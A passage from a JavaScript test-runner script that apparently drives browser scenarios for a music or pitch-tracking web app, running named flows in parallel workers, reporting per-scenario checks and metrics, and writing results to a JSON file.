    await browser.close();
    site.close();
  }
  return out;
}

const FLOWS = [
  ['duet', flowDuet],
  ['engines', flowEngines],
  ['stored-data', flowStoredData],
  ['hostile-midi', flowHostileMidi],
  ['locked-down', flowLockedDown],
  ['installable', flowInstallable],
  ['own-songs', flowOwnSongs],
  ['embedded', flowEmbedded],
  ['menu', flowMenu],
  ['touch', flowTouch],
  ['strip', flowStrip],
  ['fingers', flowFingers],
  ['keyboard-pause', flowKeyboardPause],
  ['listen', flowDemo],
  ['mic-refused', flowMicRefused],
  ['real-stream', flowRealStream],
  ['safari-session', flowSafariSession],
  ['mic-pause', flowMicPause],
];

// ---- runner ---------------------------------------------------------------------------

const pick = (name) => words.length === 0 || words.some((w) => name.includes(w));
const units = [];
for (const f of FLIGHTS) {
  if (!pick(f.name)) continue;
  units.push({
    name: f.name,
    run: async () => {
      const r = await fly(f);
      const checks = f.check(r).map(([d, ok, note]) => [d, ok, note || '']);
      checks.push(['no console errors', r.problems.length === 0, r.problems.join(' | ')]);
      const info = `${pct(r.accuracy)} · ${r.hit}/${r.judged} notes · median ${r.medianCents.toFixed(0)}¢ · echo ${r.echo.state}${r.echo.peak ? ` ${(r.echo.delay * 1000).toFixed(0)} ms` : ''} · lag ${(r.lag * 1000).toFixed(0)} ms · ${r.fps} fps · engines ${r.fx.glow.toFixed(2)}, ${Math.round(r.fx.sparks)} sparks`;
      return { checks, info, raw: r };
    },
  });
}
for (const [name, fn] of FLOWS) {
  if (!pick(name)) continue;
  units.push({ name, run: async () => ({ checks: await fn(), info: '' }) });
}

const results = [];
let next = 0;
async function worker() {
  while (next < units.length) {
    const u = units[next++];
    const t0 = Date.now();
    let res;
    try {
      res = await u.run();
    } catch (err) {
      res = { checks: [['ran to the end', false, String(err && err.message ? err.message : err).split('\n')[0]]], info: '' };
    }
    const failed = res.checks.filter((c) => !c[1]);
    results.push({ name: u.name, ...res, failed: failed.length, seconds: Math.round((Date.now() - t0) / 1000) });
    console.log(`${failed.length ? 'FAIL' : 'ok  '} ${u.name}${res.info ? `  (${res.info})` : ''}  ${Math.round((Date.now() - t0) / 1000)} s`);
    for (const [d, ok, note] of res.checks) if (!ok) console.log(`       ✗ ${d}${note ? `  [${note}]` : ''}`);
  }
}
await Promise.all(Array.from({ length: Math.max(1, Math.min(jobs, units.length)) }, worker));

const total = results.reduce((a, r) => a + r.checks.length, 0);
const bad = results.reduce((a, r) => a + r.failed, 0);
fs.writeFileSync(path.join(work, 'results.json'), JSON.stringify(results, null, 1));
console.log(`\n${results.length} scenarios, ${total} checks, ${bad} failed`);
process.exit(bad ? 1 : 0);
